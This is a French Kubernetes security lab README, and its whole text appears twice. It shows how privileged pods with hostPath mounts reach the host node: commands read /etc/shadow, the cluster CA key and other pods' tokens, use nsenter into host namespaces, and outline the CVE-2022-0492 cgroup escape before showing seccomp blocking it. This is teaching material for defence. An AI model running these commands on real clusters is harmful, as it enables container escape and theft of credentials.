# Lab 01 — Sans Sandbox : Comprendre la Surface d'Attaque

> **Durée** : 20-30 min
> **Objectif** : Démontrer concrètement ce qu'un container non isolé peut faire sur l'hôte
> **Pré-requis** : minikube ou kind, kubectl

---

## ⚠️ Contexte

Ce lab montre des **techniques d'exploitation réelles**. Toutes les manipulations se font dans un environnement de lab **isolé**. Ne jamais reproduire en production.

---

## Setup de l'environnement

### Option A — minikube (recommandé)
```bash
# Lancer minikube
minikube start --driver=docker --kubernetes-version=v1.29.0

# Vérifier
kubectl get nodes
```

### Option B — kind
```bash
cat <<EOF | kind create cluster --config=-
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
name: sandbox-lab
nodes:
- role: control-plane
- role: worker
EOF
```

---

## Étape 1 — Container normal (non-root)

Déployer un container "sain" :

```bash
kubectl apply -f manifests/01-safe-pod.yaml
```

```bash
# Entrer dans le container
kubectl exec -it safe-pod -- sh

# Observer les limitations
whoami        # → nobody ou uid 1000
id            # → uid=1000 gid=1000
ps aux        # → seulement les processus du container
cat /proc/1/cgroup  # → cgroups isolés
hostname      # → nom du pod, pas de l'hôte
exit
```

**Résultat attendu** : Le container est bien isolé, aucun accès à l'hôte.

---

## Étape 2 — Container root sans restrictions

```bash
kubectl apply -f manifests/02-root-pod.yaml
kubectl exec -it root-pod -- sh

whoami        # → root !
id            # → uid=0 gid=0
```

Mais on reste dans le namespace du container... pour l'instant.

---

## Étape 3 — Container privilegié : l'escalade

```bash
kubectl apply -f manifests/03-privileged-pod.yaml
kubectl exec -it privileged-pod -- sh
```

### 3.1 Accéder au filesystem de l'hôte via hostPath

> Le manifest monte directement `/` du node dans `/mnt/host` via `hostPath`.
> Pas besoin de monter un device — on a déjà accès à tout.

```bash
# Le filesystem COMPLET du node hôte est accessible ici
ls /mnt/host/
# → bin  boot  dev  etc  home  lib  proc  root  sys  tmp  usr  var  ...

# Lire des fichiers sensibles de l'HÔTE
cat /mnt/host/etc/shadow
# → root:*:... (hashes des mots de passe du NODE)

cat /mnt/host/etc/kubernetes/pki/ca.key 2>/dev/null
# → -----BEGIN EC PRIVATE KEY----- 🚨 Clé privée CA du cluster !

ls /mnt/host/root/
# → contenu du home root du node
```

### 3.2 Lire les secrets Kubernetes stockés sur le node

```bash
# Les secrets montés dans d'autres pods sont sur le disque du node
find /mnt/host/var/lib/kubelet/pods/ -name "*.token" 2>/dev/null | head -5
# → tokens de service accounts d'autres pods !

# Certificats du cluster
ls /mnt/host/etc/kubernetes/pki/
# → apiserver.key, ca.key, etcd/... 🚨
```

### 3.3 Accéder aux namespaces de l'hôte via /proc-host

```bash
# On a monté /proc du node dans /proc-host
ls /proc-host/1/ns/
# → on voit les namespaces du processus init de l'HÔTE

# Lire l'environnement du processus 1 de l'hôte
cat /proc-host/1/environ | tr '\0' '\n' | head -20
```

### 3.4 Lancer un processus dans le namespace hôte (nsenter)
```bash
# Installer nsenter dans le container ubuntu
apt-get update -qq && apt-get install -y -qq util-linux 2>/dev/null

# nsenter via /proc-host (notre mount du /proc du node)
nsenter --target 1 --mount=/proc-host/1/ns/mnt \
  --uts=/proc-host/1/ns/uts \
  --ipc=/proc-host/1/ns/ipc \
  --net=/proc-host/1/ns/net \
  -- hostname
# → nom du NODE hôte (pas du pod) 🚨

# Ou plus simple : utiliser le /proc-host pour lire des infos du node
cat /proc-host/1/cmdline | tr '\0' ' '
# → /sbin/init (processus init du NODE)
```

```bash
exit  # Sortir du pod
```

---

## Étape 4 — CVE-2022-0492 (cgroup escape) — Comprendre le vecteur

> ⚠️ **Note kind/cgroup v2** : La CVE originale exploite `release_agent` qui n'existe qu'en cgroup v1.
> Kind moderne tourne en cgroup v2 — l'exploit direct n'est pas reproductible sans modifier le kernel hôte.
> On démontre à la place **pourquoi c'est dangereux** et **ce que seccomp bloque**.

### Ce que fait la CVE-2022-0492

```
Container (privileged)
    │
    ├─ mount -t cgroup -o memory cgroup /tmp/cgrp   ← syscall mount()
    ├─ echo 1 > /tmp/cgrp/x/notify_on_release
    ├─ echo "/cmd" > /tmp/cgrp/release_agent         ← pointe vers un script
    └─ sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"   ← déclenche release_agent
                                                      → /cmd s'exécute en ROOT sur l'HÔTE
```

Le vecteur clé = **syscall `mount()`** depuis un container privilegié.

### Démonstration : ce qu'on peut faire avec privileged + hostPath

```bash
kubectl apply -f manifests/04-cgroup-escape-demo.yaml
kubectl exec -it cgroup-escape-demo -- bash
```

```bash
# 1. Vérifier la version cgroup du node
stat -fc %T /sys/fs/cgroup/
# "cgroup2fs" → v2 (kind moderne)
# "tmpfs"     → v1 (exploit CVE direct possible)

# 2. Le manifest a monté /sys/fs/cgroup du HOST dans /host-cgroup
ls /host-cgroup/
# → on voit les cgroups du NODE hôte directement

# 3. Vérifier qu'on est bien dans les cgroups du HOST
cat /proc/1/cgroup
# → montre les cgroups réels du node

# 4. Avec cgroup v2, le vecteur équivalent : accès en écriture aux cgroups host
# On peut lire/écrire les paramètres cgroup d'AUTRES containers sur le node
find /host-cgroup/ -name "memory.limit_in_bytes" 2>/dev/null | head -5
# → paramètres mémoire d'autres pods accessibles en écriture 🚨

# 5. Démontrer l'accès root au filesystem hôte (déjà vu étape 3)
ls /mnt/host/etc/kubernetes/pki/ 2>/dev/null
# → clés PKI du cluster = game over même sans cgroup escape
```

### Ce que seccomp aurait bloqué (cgroup v1)

```bash
# Simuler ce que seccomp RuntimeDefault aurait fait :
# Le syscall mount() est dans la blocklist du profil RuntimeDefault
# → CVE-2022-0492 stoppée dès la première ligne de l'exploit

# Vérifier sur un pod avec seccomp :
kubectl run seccomp-test --image=ubuntu:22.04 \
  --overrides='{"spec":{"securityContext":{"seccompProfile":{"type":"RuntimeDefault"}},"containers":[{"name":"seccomp-test","image":"ubuntu:22.04","command":["sleep","3600"],"securityContext":{"privileged":true}}]}}' \
  -- sleep 3600

kubectl exec -it seccomp-test -- bash -c \
  "mkdir /tmp/t && mount -t tmpfs tmpfs /tmp/t 2>&1"
# → Operation not permitted ✅ seccomp bloque mount même avec privileged=true

kubectl delete pod seccomp-test
```

### Résumé visuel pour les auditeurs

```
CVE-2022-0492 kill chain :
─────────────────────────────────────────────────────────
privileged=true
    └─► mount() [syscall]          ← BLOQUÉ par Seccomp
            └─► release_agent      ← BLOQUÉ par AppArmor
                    └─► RCE HOST   ← BLOQUÉ par gVisor/Kata
─────────────────────────────────────────────────────────
Chaque layer de sandbox coupe la kill chain plus tôt.
```

---

---

## Résumé des vulnérabilités démontrées

| Vecteur | Impact | Mitigation |
|---|---|---|
| Container privilegié | Root sur l'hôte complet | Interdire `privileged: true` |
| Mount de /dev | Accès disques hôte | Seccomp `mount` bloqué |
| nsenter via /proc/1 | Escape namespace complet | Masquer /proc hôte |
| cgroup release_agent | Exec root hôte | Seccomp + AppArmor |

---

## Nettoyage

```bash
kubectl delete -f manifests/
```

---

## Ce que vous allez corriger dans les labs suivants

- **Lab 02** : Seccomp bloque `mount`, `ptrace`, `nsenter`
- **Lab 03** : AppArmor restreint les chemins montables
- **Lab 04** : gVisor intercepte TOUS les syscalls dans un kernel virtuel
- **Lab 05** : Kata isole dans une VM dédiée

---

## ✅ Test de validation

```bash
./test.sh
```
# Lab 01 — Sans Sandbox : Comprendre la Surface d'Attaque

> **Durée** : 20-30 min
> **Objectif** : Démontrer concrètement ce qu'un container non isolé peut faire sur l'hôte
> **Pré-requis** : minikube ou kind, kubectl

---

## ⚠️ Contexte

Ce lab montre des **techniques d'exploitation réelles**. Toutes les manipulations se font dans un environnement de lab **isolé**. Ne jamais reproduire en production.

---

## Setup de l'environnement

### Option A — minikube (recommandé)
```bash
# Lancer minikube
minikube start --driver=docker --kubernetes-version=v1.29.0

# Vérifier
kubectl get nodes
```

### Option B — kind
```bash
cat <<EOF | kind create cluster --config=-
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
name: sandbox-lab
nodes:
- role: control-plane
- role: worker
EOF
```

---

## Étape 1 — Container normal (non-root)

Déployer un container "sain" :

```bash
kubectl apply -f manifests/01-safe-pod.yaml
```

```bash
# Entrer dans le container
kubectl exec -it safe-pod -- sh

# Observer les limitations
whoami        # → nobody ou uid 1000
id            # → uid=1000 gid=1000
ps aux        # → seulement les processus du container
cat /proc/1/cgroup  # → cgroups isolés
hostname      # → nom du pod, pas de l'hôte
exit
```

**Résultat attendu** : Le container est bien isolé, aucun accès à l'hôte.

---

## Étape 2 — Container root sans restrictions

```bash
kubectl apply -f manifests/02-root-pod.yaml
kubectl exec -it root-pod -- sh

whoami        # → root !
id            # → uid=0 gid=0
```

Mais on reste dans le namespace du container... pour l'instant.

---

## Étape 3 — Container privilegié : l'escalade

```bash
kubectl apply -f manifests/03-privileged-pod.yaml
kubectl exec -it privileged-pod -- sh
```

### 3.1 Accéder au filesystem de l'hôte via hostPath

> Le manifest monte directement `/` du node dans `/mnt/host` via `hostPath`.
> Pas besoin de monter un device — on a déjà accès à tout.

```bash
# Le filesystem COMPLET du node hôte est accessible ici
ls /mnt/host/
# → bin  boot  dev  etc  home  lib  proc  root  sys  tmp  usr  var  ...

# Lire des fichiers sensibles de l'HÔTE
cat /mnt/host/etc/shadow
# → root:*:... (hashes des mots de passe du NODE)

cat /mnt/host/etc/kubernetes/pki/ca.key 2>/dev/null
# → -----BEGIN EC PRIVATE KEY----- 🚨 Clé privée CA du cluster !

ls /mnt/host/root/
# → contenu du home root du node
```

### 3.2 Lire les secrets Kubernetes stockés sur le node

```bash
# Les secrets montés dans d'autres pods sont sur le disque du node
find /mnt/host/var/lib/kubelet/pods/ -name "*.token" 2>/dev/null | head -5
# → tokens de service accounts d'autres pods !

# Certificats du cluster
ls /mnt/host/etc/kubernetes/pki/
# → apiserver.key, ca.key, etcd/... 🚨
```

### 3.3 Accéder aux namespaces de l'hôte via /proc-host

```bash
# On a monté /proc du node dans /proc-host
ls /proc-host/1/ns/
# → on voit les namespaces du processus init de l'HÔTE

# Lire l'environnement du processus 1 de l'hôte
cat /proc-host/1/environ | tr '\0' '\n' | head -20
```

### 3.4 Lancer un processus dans le namespace hôte (nsenter)
```bash
# Installer nsenter dans le container ubuntu
apt-get update -qq && apt-get install -y -qq util-linux 2>/dev/null

# nsenter via /proc-host (notre mount du /proc du node)
nsenter --target 1 --mount=/proc-host/1/ns/mnt \
  --uts=/proc-host/1/ns/uts \
  --ipc=/proc-host/1/ns/ipc \
  --net=/proc-host/1/ns/net \
  -- hostname
# → nom du NODE hôte (pas du pod) 🚨

# Ou plus simple : utiliser le /proc-host pour lire des infos du node
cat /proc-host/1/cmdline | tr '\0' ' '
# → /sbin/init (processus init du NODE)
```

```bash
exit  # Sortir du pod
```

---

## Étape 4 — CVE-2022-0492 (cgroup escape) — Comprendre le vecteur

> ⚠️ **Note kind/cgroup v2** : La CVE originale exploite `release_agent` qui n'existe qu'en cgroup v1.
> Kind moderne tourne en cgroup v2 — l'exploit direct n'est pas reproductible sans modifier le kernel hôte.
> On démontre à la place **pourquoi c'est dangereux** et **ce que seccomp bloque**.

### Ce que fait la CVE-2022-0492

```
Container (privileged)
    │
    ├─ mount -t cgroup -o memory cgroup /tmp/cgrp   ← syscall mount()
    ├─ echo 1 > /tmp/cgrp/x/notify_on_release
    ├─ echo "/cmd" > /tmp/cgrp/release_agent         ← pointe vers un script
    └─ sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"   ← déclenche release_agent
                                                      → /cmd s'exécute en ROOT sur l'HÔTE
```

Le vecteur clé = **syscall `mount()`** depuis un container privilegié.

### Démonstration : ce qu'on peut faire avec privileged + hostPath

```bash
kubectl apply -f manifests/04-cgroup-escape-demo.yaml
kubectl exec -it cgroup-escape-demo -- bash
```

```bash
# 1. Vérifier la version cgroup du node
stat -fc %T /sys/fs/cgroup/
# "cgroup2fs" → v2 (kind moderne)
# "tmpfs"     → v1 (exploit CVE direct possible)

# 2. Le manifest a monté /sys/fs/cgroup du HOST dans /host-cgroup
ls /host-cgroup/
# → on voit les cgroups du NODE hôte directement

# 3. Vérifier qu'on est bien dans les cgroups du HOST
cat /proc/1/cgroup
# → montre les cgroups réels du node

# 4. Avec cgroup v2, le vecteur équivalent : accès en écriture aux cgroups host
# On peut lire/écrire les paramètres cgroup d'AUTRES containers sur le node
find /host-cgroup/ -name "memory.limit_in_bytes" 2>/dev/null | head -5
# → paramètres mémoire d'autres pods accessibles en écriture 🚨

# 5. Démontrer l'accès root au filesystem hôte (déjà vu étape 3)
ls /mnt/host/etc/kubernetes/pki/ 2>/dev/null
# → clés PKI du cluster = game over même sans cgroup escape
```

### Ce que seccomp aurait bloqué (cgroup v1)

```bash
# Simuler ce que seccomp RuntimeDefault aurait fait :
# Le syscall mount() est dans la blocklist du profil RuntimeDefault
# → CVE-2022-0492 stoppée dès la première ligne de l'exploit

# Vérifier sur un pod avec seccomp :
kubectl run seccomp-test --image=ubuntu:22.04 \
  --overrides='{"spec":{"securityContext":{"seccompProfile":{"type":"RuntimeDefault"}},"containers":[{"name":"seccomp-test","image":"ubuntu:22.04","command":["sleep","3600"],"securityContext":{"privileged":true}}]}}' \
  -- sleep 3600

kubectl exec -it seccomp-test -- bash -c \
  "mkdir /tmp/t && mount -t tmpfs tmpfs /tmp/t 2>&1"
# → Operation not permitted ✅ seccomp bloque mount même avec privileged=true

kubectl delete pod seccomp-test
```

### Résumé visuel pour les auditeurs

```
CVE-2022-0492 kill chain :
─────────────────────────────────────────────────────────
privileged=true
    └─► mount() [syscall]          ← BLOQUÉ par Seccomp
            └─► release_agent      ← BLOQUÉ par AppArmor
                    └─► RCE HOST   ← BLOQUÉ par gVisor/Kata
─────────────────────────────────────────────────────────
Chaque layer de sandbox coupe la kill chain plus tôt.
```

---

---

## Résumé des vulnérabilités démontrées

| Vecteur | Impact | Mitigation |
|---|---|---|
| Container privilegié | Root sur l'hôte complet | Interdire `privileged: true` |
| Mount de /dev | Accès disques hôte | Seccomp `mount` bloqué |
| nsenter via /proc/1 | Escape namespace complet | Masquer /proc hôte |
| cgroup release_agent | Exec root hôte | Seccomp + AppArmor |

---

## Nettoyage

```bash
kubectl delete -f manifests/
```

---

## Ce que vous allez corriger dans les labs suivants

- **Lab 02** : Seccomp bloque `mount`, `ptrace`, `nsenter`
- **Lab 03** : AppArmor restreint les chemins montables
- **Lab 04** : gVisor intercepte TOUS les syscalls dans un kernel virtuel
- **Lab 05** : Kata isole dans une VM dédiée

---

## ✅ Test de validation

```bash
./test.sh
```
